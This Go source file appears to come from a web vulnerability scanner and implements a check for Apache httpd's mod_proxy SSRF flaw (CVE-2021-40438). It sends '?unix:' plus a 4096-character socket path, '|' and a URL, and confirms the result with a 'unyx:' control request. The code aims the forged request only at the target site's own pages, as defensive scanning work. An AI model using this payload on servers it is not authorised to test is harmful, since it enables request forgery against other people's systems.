package apps

import (
	"context"
	"net/http"
	"net/url"
	"path"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/htmlx"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(ApacheProxySSRF{}) }

const ruleApacheProxySSRF = "app.apache.cve-2021-40438"

// udsLength is how many characters follow "unix:": past PATH_MAX once
// Apache joins them to its runtime directory, so the socket path is dropped
// and the URL after "|" is fetched. Never fewer: a short one is taken as a
// socket, which Apache then keeps trying for later visitors' requests.
const udsLength = 4096

// maxProxyPaths bounds the pages tried as proxied paths, and
// maxKnownQ the other pages compared against each (besides a path that
// doesn't exist).
const (
	maxProxyPaths = 30
	maxKnownQ     = 2
)

// ApacheProxySSRF checks Apache httpd's mod_proxy for CVE-2021-40438
// (2.4.48 and earlier): on a reverse-proxied path, a query of "unix:", a
// long socket path, "|", and a URL makes the server fetch that URL instead
// of its backend. To show it without sending the server anywhere else, the
// URL is another page of the site itself: requested on page P, the
// response is page Q's (a same-length "unyx:" control returns P). Apache
// keeps the connection it opened in its pool for later requests; pointed
// at the site itself, they still get the right pages (a third party's
// address would hand visitors that party's responses: why the usual
// proofs of concept aren't used). It needs the server to reach its own
// public name. Validated on 2.4.48 (the whole site and one path proxied)
// and 2.4.49 (fixed), and that visitors' requests stay correct after
// probes, in test/labs/apache-proxy.
type ApacheProxySSRF struct{}

func (ApacheProxySSRF) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.apache.proxy-ssrf",
		Name: "Apache httpd mod_proxy SSRF (CVE-2021-40438)",
		Description: "On pages that may be reverse-proxied, sends \"?unix:\" with a long socket path and another page " +
			"of the site after \"|\", and reports pages that answer with that other page.",
		Phase:    engine.PhaseActive,
		Requires: []engine.Requirement{stack.Shows(stack.Server, "apache")},
		// 2.4.48 and earlier; the unix: socket syntax came in 2.4.7, but older
		// lines aren't ruled out.
		Affects:       []engine.Affected{{Product: "apache_httpd", Versions: []string{"<=2.4.48"}}},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "apache", "ssrf"},
		Rules:         []string{ruleApacheProxySSRF},
	}
}

// proxyPaths are the target and up to 29 more paths under different
// first path segments, from crawled pages and the links on them (an API a
// page links to isn't always crawled): a reverse proxy is usually the
// whole site or one prefix of it.
func proxyPaths(env *engine.Env) []string {
	out := []string{"/"}
	seen := map[string]bool{"": true}
	add := func(u *url.URL) {
		if !sameOrigin(env.Target, u) || len(out) >= maxProxyPaths {
			return
		}
		first, _, _ := strings.Cut(strings.TrimPrefix(u.Path, "/"), "/")
		if !seen[first] {
			seen[first] = true
			out = append(out, u.Path)
		}
	}
	for _, ex := range pages(env) {
		if ex.Request.Method == http.MethodGet && ex.Response.StatusCode == http.StatusOK {
			add(ex.Request.URL)
		}
		if isHTML(ex) {
			links, _ := htmlx.Parse(ex.Request.URL, ex.Body)
			for _, l := range links {
				add(l)
			}
		}
	}
	return out
}

func (ApacheProxySSRF) Run(ctx context.Context, env *engine.Env) error {
	paths := proxyPaths(env)
	for _, p := range paths {
		if err := ctx.Err(); err != nil {
			return err
		}
		if f := testProxySSRF(ctx, env, p, paths); f != nil {
			env.Emit(*f)
			return nil
		}
	}
	return nil
}

func ssrfGet(ctx context.Context, env *engine.Env, u string) *httpx.Exchange {
	ex, err := env.HTTP.Get(ctx, u)
	if err != nil {
		return nil
	}
	return ex
}

func testProxySSRF(ctx context.Context, env *engine.Env, p string, paths []string) *finding.Finding {
	origin := &url.URL{Scheme: env.Target.Scheme, Host: env.Target.Host}
	at := func(s string) string { return origin.ResolveReference(&url.URL{Path: s}).String() }
	a := ssrfGet(ctx, env, at(p))
	if a == nil || a.Response.StatusCode != http.StatusOK {
		return nil
	}
	// Q: a path whose answer is the same whether Apache opens a connection
	// to the URL named (the site itself, which proxies it again) or reuses
	// one to its backend, which ignores the host and asks for Q's path:
	// another page in P's section, or a path that doesn't exist in P's
	// directory (the backend's 404).
	dir := path.Dir(p)
	if strings.HasSuffix(p, "/") {
		dir = strings.TrimSuffix(p, "/")
	}
	first := func(s string) string { f, _, _ := strings.Cut(strings.TrimPrefix(s, "/"), "/"); return f }
	var qs []string
	for _, q := range paths {
		if q != p && (p == "/" || first(q) == first(p)) && len(qs) < maxKnownQ {
			qs = append(qs, q)
		}
	}
	qs = append(qs, strings.TrimSuffix(dir, "/")+"/yw"+strings.ToLower(inject.Letters(12)))
	for _, q := range qs {
		if err := ctx.Err(); err != nil {
			return nil
		}
		q1, q2 := ssrfGet(ctx, env, at(q)), ssrfGet(ctx, env, at(q))
		if q1 == nil || q2 == nil {
			continue
		}
		cmp := inject.NewComparer(q1, q2)
		if cmp.Same(a, q1) {
			continue // P and Q look alike: the answer couldn't tell them apart
		}
		targets := []string{at(q)}
		if origin.Scheme == "https" {
			plain := *origin
			plain.Scheme = "http"
			targets = append(targets, plain.ResolveReference(&url.URL{Path: q}).String())
		}
		for _, qurl := range targets {
			uds := strings.Repeat("A", udsLength)
			ex := ssrfGet(ctx, env, at(p)+"?unix:"+uds+"|"+qurl)
			if ex == nil || !cmp.Same(ex, q1) {
				continue
			}
			control := ssrfGet(ctx, env, at(p)+"?unyx:"+uds+"|"+qurl)
			if control == nil || cmp.Same(control, q1) {
				continue
			}
			ev := ex.Evidence()
			ev.Payload = p + "?unix:A…(" + strconv.Itoa(udsLength) + ")|" + qurl
			if ev.Request != nil {
				ev.Request.URL = at(p) + "?unix:A…(" + strconv.Itoa(udsLength) + ")|" + qurl
			}
			ev.Data = map[string]string{
				"requested": qurl,
				"shown":     "the page at " + p + " answered as " + q + " does: the proxy requested the URL named in the query",
				"control":   "the same request with \"unyx:\" answered with " + p + "'s own page",
			}
			return &finding.Finding{RuleID: ruleApacheProxySSRF, Confidence: finding.ConfidenceCertain,
				Location: finding.Location{URL: at(p), Method: http.MethodGet}, Evidence: ev}
		}
	}
	return nil
}
